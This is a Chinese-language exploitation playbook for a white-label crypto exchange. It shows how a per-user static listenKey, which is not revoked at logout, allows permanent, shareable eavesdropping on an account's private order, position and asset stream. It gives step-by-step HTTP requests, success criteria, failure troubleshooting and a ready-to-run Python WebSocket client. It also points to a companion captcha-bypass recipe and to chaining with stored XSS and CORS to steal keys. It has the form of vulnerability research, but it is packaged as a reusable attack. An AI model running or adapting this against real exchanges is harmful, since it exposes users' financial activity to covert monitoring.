# 交易所私有流 listenKey：静态签发 + 登出不吊销 → 永久可复用的账户私有推送监听权

## 0. 指纹与前置
- 目标形态：Spring Cloud 网关前置的白标交易所，路径前缀 `/futures/fapi/...`（合约）、`/pro/...`（现货/用户中心）、`/uc/...`（用户中心）。
- 公共头（走网关必带，缺了会走错路由/租户）：
  ```
  platform: web
  version: 1.0.0
  tenantId: <租户号，dev 部署实测为 3>
  ```
- 需要一个**有效账号 JWT**。本产品可直接自建：`POST /uc/p/register`（不校验短信/滑块）→ `POST /uc/p/login/first` 拿 `prefixAuth` → `POST /uc/p/login/second` 拿 token。详见本库 `aeget-uc-p-register-verifycode-geetest-bypass`。
- 需要能对 443 发 WebSocket Upgrade，裸 socket 即可（不要依赖 websocket-client 库；部分部署对额外头/子协议敏感）。

## 1. 取私有流凭证
```http
GET /futures/fapi/user/v1/user/listen-key HTTP/1.1
Host: <TARGET>
Authorization: <JWT>
platform: web
version: 1.0.0
tenantId: 3
```
```json
{"code":0,"msg":"success","data":"<32 位大写 hex>"}
```
同型接口（同一后端，另一条链）：
```http
GET /pro/u/ws/token HTTP/1.1
Host: <TARGET>
Authorization: <JWT>
```
```json
{"code":0,"msg":"success","data":"<32 位大写 hex>"}
```
`/futures/dapi/user/v1/user/listen-key` 与 fapi 前缀返回**同一个值**（dapi/fapi 只是交易域的路径区别，凭证是账号级的）。

## 2. 判"静态"：换登录会话，看值变不变
同一账号重新走 `login/first` + `login/second` 拿新 JWT，再次 GET 步骤 1 的接口。
- data 与上次逐字节相同 ⇒ 凭证按用户静态生成，**不随会话轮换**。
- 实测：18:32、19:26、19:28、19:29 四次独立登录取值完全一致；fapi/dapi 一致。

## 3. 判"登出不吊销"
```http
POST /uc/u/user/logout HTTP/1.1
Host: <TARGET>
Authorization: <JWT>
Content-Length: 0
```
```json
{"code":0,"msg":"success","data":null}
```
随后确认会话真的失效（否则后面结论不成立）：
```http
GET /uc/u/user/infos HTTP/1.1
Host: <TARGET>
Authorization: <JWT>
```
```
HTTP/1.1 403   (0 字节)
```
→ 此时 token 已废，但步骤 1 拿到的 listenKey **照旧可用**（见步骤 4）。

## 4. WS 订阅：只凭 listenKey，不需要任何 token
```http
GET /ws/user HTTP/1.1
Host: <TARGET>
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: <16 字节随机数的 base64>
Sec-WebSocket-Version: 13
Origin: https://<TARGET>
User-Agent: Mozilla/5.0
```
```
HTTP/1.1 101 Switching Protocols
```
升级后发**文本帧**：
```json
{"req":"sub_user","listenKey":"<步骤1的 32 位 hex>"}
```
回显：
```
"succeed"
```
判据：**收到 "succeed" 且没有 "invalid_listen_key"** = 订阅成功，之后该连接会持续收到该账号的订单/持仓/资产变更推送。

## 5. 阴性对照（必做，否则"仅 succeed"没有说服力）
同一连接、同一 URL，先发一个全 0 的 key：
```json
{"req":"sub_user","listenKey":"00000000000000000000000000000000"}
```
回显：
```
"invalid_listen_key"
"succeed"
```
→ 说明服务端确实校验 key 存在性，步骤 4 只回 "succeed" 就是 key 有效。

## 6. 并发共享判据
同时建立 3 条 `/ws/user` 连接，各自发同一个 listenKey 的 `sub_user` 帧：
- 3 条全部 `101` + `"succeed"`；
- 15s 内无 `close`、无 `invalid_listen_key`、无互踢。
⇒ 无单会话约束，同一泄漏 key 可被任意多人同时监听。

## 7. 判据速查
| 现象 | 结论 |
|---|---|
| listen-key 接口 200 `code:0` + 32 位大写 hex | 拿到私有流凭证 |
| 多次登录后取到的 hex 逐字节相同 | 按用户静态，不轮换 |
| logout 200 后 `/uc/u/user/infos` 403，旧 key 仍 `succeed` | 登出不吊销，无生命周期管理 |
| 随机 key → `invalid_listen_key` | 服务端有存在性校验，`succeed` 可信 |
| 3 条并发全部 `succeed` | 可共享，无单连接约束 |
| 取 key 接口 401/403 | JWT 无效、缺 tenantId、或该部署挂反爬 |

## 8. 失败/误判的常见原因
1. **拿现货 key 打 `/ws/user`**：现货 `/pro/u/ws/token` 的值在 `/ws/user` 上回 `invalid_listen_key`（两个域的 key 不通用），不要因此判定"key 无效"。
2. **`/ws/socket`、`/ws/market` 不认这个 key**：这几条是无鉴权行情/公共通道，发 `sub_user` 无回显是正常，不代表失败。
3. **HTTP 200 而不是 101**：Upgrade 头不全（缺 `Connection: Upgrade` 或 `Sec-WebSocket-Version: 13`）、被中间代理剥掉了 Upgrade、或路径写错。经 HTTP 代理时 WS 常被断，尽量直连或让代理透传。
4. **帧不回显**：必须发**文本帧（opcode 0x1）**且带 mask；发二进制帧或未 mask 的帧服务端会直接断。
5. **缺 `tenantId` 头**：listen-key 接口会 403/走错租户，看起来像"没权限"。
6. **误把"只有 succeed"当作失败**：该实现先回业务结果再回通用 `succeed`，两帧要分开读。

## 9. 已证否的路线（阴性结论，别再耗轮次）
- **从公开信息推导 key**：尝试用 query 参数指定他人身份（`?userId=`、`?tel=`、`?accountId=`、`?id=`，多个候选 id 与手机号）→ 一律返回调用者自己的 key，未出现他人 key；该凭证为随机 hex，非 userId 的 hash/编码，可推性 oracle 阴性。
- **跨账号订阅**：未取得"别人的 key 能订到自己连接"以外的跨账号证明路径，本轮未实现跨账号。
- **轮换/吊销接口**：不存在 `/listen-key/refresh`、`/listen-key/delete` 一类通道（返回 404/网关错误），说明设计上就没有生命周期管理。

## 10. 影响面
- 一次泄漏 = 永久监听权：key 不轮换、登出不吊销、无过期，泄漏后**没有任何自救手段**（改密码导致的会话失效也不影响该 key，需按同法复测确认）。
- 可共享、可多连接并发 → 泄漏面从"单人"放大到"任意拿到 key 的人"，且受害者侧无感知。
- 与同产品的存储型 XSS（`/uc/u/file/upload` 同源代理）、CORS 任意 Origin、日志/抓包链路组合时，listenKey 是最容易顺手带走的一个高价值凭据。

## 11. RFC6455 裸客户端（实测脚本，改 WSHOST 即用）

```python
#!/usr/bin/env python3
import socket,ssl,base64,os,sys,json,time,struct,threading
HOST=os.environ.get('WSHOST','<TARGET>')
UA=os.environ.get('ARTEX_UA','Mozilla/5.0')
def connect(path='/ws/user',timeout=15,extra=None):
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    raw=socket.create_connection((HOST,443),timeout=timeout)
    sock=ctx.wrap_socket(raw,server_hostname=HOST)
    key=base64.b64encode(os.urandom(16)).decode()
    hdrs=[f"GET {path} HTTP/1.1",f"Host: {HOST}","Upgrade: websocket","Connection: Upgrade",
          f"Sec-WebSocket-Key: {key}","Sec-WebSocket-Version: 13",f"Origin: https://{HOST}",
          f"User-Agent: {UA}","Accept-Language: en-US,en;q=0.9","Accept-Encoding: identity"]
    if extra:
        for k,v in extra.items(): hdrs.append(f"{k}: {v}")
    sock.sendall(("\r\n".join(hdrs)+"\r\n\r\n").encode())
    buf=b''
    sock.settimeout(10)
    while b'\r\n\r\n' not in buf:
        d=sock.recv(4096)
        if not d: break
        buf+=d
    head,_,rest=buf.partition(b'\r\n\r\n')
    lines=head.decode('latin1').split('\r\n')
    return sock,rest,lines
def send_frame(sock,opcode,payload):
    if isinstance(payload,str): payload=payload.encode()
    hdr=bytes([0x80|opcode]); ln=len(payload); mask=os.urandom(4)
    if ln<126: hdr+=bytes([0x80|ln])
    elif ln<65536: hdr+=bytes([0x80|126])+struct.pack('>H',ln)
    else: hdr+=bytes([0x80|127])+struct.pack('>Q',ln)
    sock.sendall(hdr+mask+bytes(b^mask[i%4] for i,b in enumerate(payload)))
class BS:
    def __init__(self,sock,initial=b''): self.sock=sock; self.buf=initial
    def rd(self,n):
        while len(self.buf)<n:
            d=self.sock.recv(max(4096,n-len(self.buf)))
            if not d: raise ConnectionError('eof')
            self.buf+=d
        o=self.buf[:n]; self.buf=self.buf[n:]; return o
def read_frame(bs):
    h=bs.rd(2); op=h[0]&0x0f; masked=h[1]&0x80; ln=h[1]&0x7f
    if ln==126: ln=struct.unpack('>H',bs.rd(2))[0]
    elif ln==127: ln=struct.unpack('>Q',bs.rd(8))[0]
    mask=bs.rd(4) if masked else b'\x00'*4
    data=bs.rd(ln) if ln else b''
    if masked: data=bytes(b^mask[i%4] for i,b in enumerate(data))
    return op,data
class Conn:
    def __init__(self,sock,rest,label):
        self.sock=sock; self.bs=BS(sock,rest); self.label=label; self.frames=[]; self.closed=False
        self.sock.settimeout(0.5)
    def send(self,obj):
        send_frame(self.sock,0x1,obj if isinstance(obj,str) else json.dumps(obj))
    def pump(self,dur):
        end=time.time()+dur
        while time.time()<end:
            try: op,data=read_frame(self.bs)
            except socket.timeout: continue
            except Exception as e:
                self.frames.append({'t':time.strftime('%H:%M:%S'),'err':str(e)}); self.closed=True; return
            t=time.strftime('%H:%M:%S')
            if op==0x9:
                send_frame(self.sock,0xA,data); self.frames.append({'t':t,'op':'ping'}); continue
            if op==0x8:
                self.frames.append({'t':t,'op':'close','data':data.decode('utf-8','replace')[:200]}); self.closed=True; return
            self.frames.append({'t':t,'op':op,'data':data.decode('utf-8','replace')[:3000]})
    def close(self):
        try: send_frame(self.sock,0x8,b''); self.sock.close()
        except Exception: pass

# 用法：
#   WSHOST=<TARGET> python3 ws_multi.py            # 单连接订阅
#   并发对照：建 3 个 Conn，各自 send({"req":"sub_user","listenKey":KEY}) 后 pump(15)
#   阴性对照：先 send 全 0 key，应回 invalid_listen_key
if __name__=='__main__':
    KEY=os.environ.get('LISTENKEY','')
    sock,rest,lines=connect('/ws/user')
    print(lines[0])
    c=Conn(sock,rest,'c0')
    if os.environ.get('NEG'): c.send({"req":"sub_user","listenKey":"0"*32}); c.pump(3)
    c.send({"req":"sub_user","listenKey":KEY}); c.pump(10)
    print(json.dumps(c.frames,ensure_ascii=False,indent=1))
    c.close()
```
